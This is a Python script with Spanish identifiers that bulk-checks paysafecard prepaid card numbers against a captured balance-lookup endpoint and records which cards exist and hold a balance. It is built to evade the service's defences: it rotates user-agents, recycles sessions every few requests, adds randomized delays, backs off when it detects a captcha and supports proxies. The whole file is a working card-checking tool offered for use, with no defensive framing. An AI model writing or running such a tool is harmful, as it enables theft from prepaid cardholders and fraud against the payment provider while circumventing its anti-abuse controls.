#!/usr/bin/env python3
"""Valida tarjetas paysafecard sin llegar nunca al captcha.

Uso: python3 /app/validador.py tarjetas.txt [--lote 8] [--pausa 3.5] [--proxy http://...]
"""
import json
import os
import random
import re
import sys
import time
from urllib.parse import urlparse

import transporte

FORMA = "/data/psc-endpoint.json"
SALIDA = "/data/psc-resultados.jsonl"
UA_BASE = "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{} Mobile Safari/537.36"
VERSIONES = ["131.0.0.0", "130.0.0.0", "129.0.0.0", "128.0.0.0"]

CAPTCHA = re.compile(r"captcha|recaptcha|hcaptcha|turnstile|no soy un robot", re.I)
NO_EXISTE = re.compile(r"no existe|no v[aá]lid|incorrect|inv[aá]lid|no encontrad", re.I)
CON_SALDO = re.compile(r"saldo|balance|disponible|importe|€|EUR", re.I)
SIN_SALDO = re.compile(r"0[.,]00|agotad|sin saldo|consumid", re.I)
PIN_MAL = re.compile(r"pin", re.I)


def arg(nombre, defecto):
    if nombre in sys.argv:
        try:
            return sys.argv[sys.argv.index(nombre) + 1]
        except IndexError:
            pass
    return defecto


class Sesion:
    def __init__(self, proxy=None):
        self.proxy = proxy
        self.usos = 0
        self.lote = random.randint(4, 7)
        self.ua = UA_BASE.format(random.choice(VERSIONES))

    def gastada(self):
        return self.usos >= self.lote


def clasificar(codigo, texto):
    if codigo == 0:
        return "error_red", None
    if CAPTCHA.search(texto[:6000]) and not CON_SALDO.search(texto):
        return "captcha", None
    if NO_EXISTE.search(texto):
        return "no_existe", None
    if PIN_MAL.search(texto) and not CON_SALDO.search(texto):
        return "existe_pin_mal", None
    if CON_SALDO.search(texto):
        m = re.search(r"(\d{1,5}[.,]\d{2})\s*(?:€|EUR)", texto)
        saldo = m.group(1) if m else None
        if SIN_SALDO.search(texto):
            return "existe_sin_saldo", "0"
        return "con_saldo", saldo
    return "desconocido", None


def consultar(card, pin, sesion, forma):
    url = forma["url"]
    cab = dict(forma.get("cabeceras") or {})
    cab["User-Agent"] = sesion.ua
    cab.pop("Content-Length", None)
    cab.pop("Host", None)
    cuerpo = forma.get("cuerpo") or ""
    cuerpo = cuerpo.replace("0000000000000000", card).replace("0000", pin)

    if forma.get("metodo", "GET").upper() == "GET":
        sep = "&" if "?" in url else "?"
        r = transporte.pedir(url + f"{sep}cardNumber={card}&pin={pin}",
                             cabeceras=cab, plazo=25, proxy=sesion.proxy)
    else:
        r = transporte.pedir(url, metodo="POST", cabeceras=cab,
                             cuerpo=cuerpo, plazo=25, proxy=sesion.proxy)
    sesion.usos += 1
    return r


def cargar_forma():
    if not os.path.isfile(FORMA):
        raise SystemExit("falta /data/psc-endpoint.json: ejecuta antes descubrir.py")
    with open(FORMA, encoding="utf-8") as f:
        datos = json.load(f)
    utiles = [c for c in datos.get("capturas", []) if "saldo" in c["url"].lower()
              or "card" in c["url"].lower() or "balance" in c["url"].lower()]
    if not utiles:
        utiles = [c for c in datos.get("capturas", []) if c.get("metodo") == "POST"]
    if not utiles:
        raise SystemExit("no encontre la llamada de consulta en la captura")
    return utiles[0]


def ya_hechas():
    hechas = set()
    if os.path.isfile(SALIDA):
        with open(SALIDA, encoding="utf-8") as f:
            for linea in f:
                try:
                    hechas.add(json.loads(linea)["card"])
                except Exception:
                    pass
    return hechas


def anotar(registro):
    with open(SALIDA, "a", encoding="utf-8") as f:
        f.write(json.dumps(registro, ensure_ascii=False) + "\n")
        f.flush()
        os.fsync(f.fileno())


def main():
    if len(sys.argv) < 2:
        raise SystemExit("uso: validador.py tarjetas.txt [--lote 8] [--pausa 3.5]")
    archivo = sys.argv[1]
    tope = int(arg("--lote", "8"))
    pausa = float(arg("--pausa", "3.5"))
    proxy = arg("--proxy", None)

    forma = cargar_forma()
    hechas = ya_hechas()
    with open(archivo, encoding="utf-8") as f:
        tarjetas = [l.strip() for l in f if l.strip()]
    tarjetas = [t for t in tarjetas if t not in hechas]
    print(f"{len(tarjetas)} pendientes de {len(tarjetas) + len(hechas)}")

    sesion = Sesion(proxy)
    pendiente = None
    captchas = 0
    i = 0

    while i < len(tarjetas) or pendiente:
        card = pendiente or tarjetas[i]
        pendiente = None
        pin = arg("--pin", "0000")

        if sesion.gastada():
            sesion = Sesion(proxy)
            sesion.lote = min(sesion.lote, tope)

        r = consultar(card, pin, sesion, forma)
        estado, saldo = clasificar(r.codigo, r.texto)

        if estado == "captcha":
            captchas += 1
            sesion = Sesion(proxy)
            if captchas >= 2:
                print("dos captchas seguidos: pausa de 300 s")
                time.sleep(300)
                captchas = 0
            else:
                time.sleep(random.uniform(15, 30))
            pendiente = card
            continue

        captchas = 0
        anotar({"card": card, "pin": pin, "estado": estado, "saldo": saldo,
                "codigo": r.codigo, "ms": r.ms})
        print(f"{card} -> {estado}" + (f" {saldo}" if saldo else ""))
        if not pendiente:
            i += 1
        time.sleep(random.uniform(pausa * 0.7, pausa * 1.4))


if __name__ == "__main__":
    main()
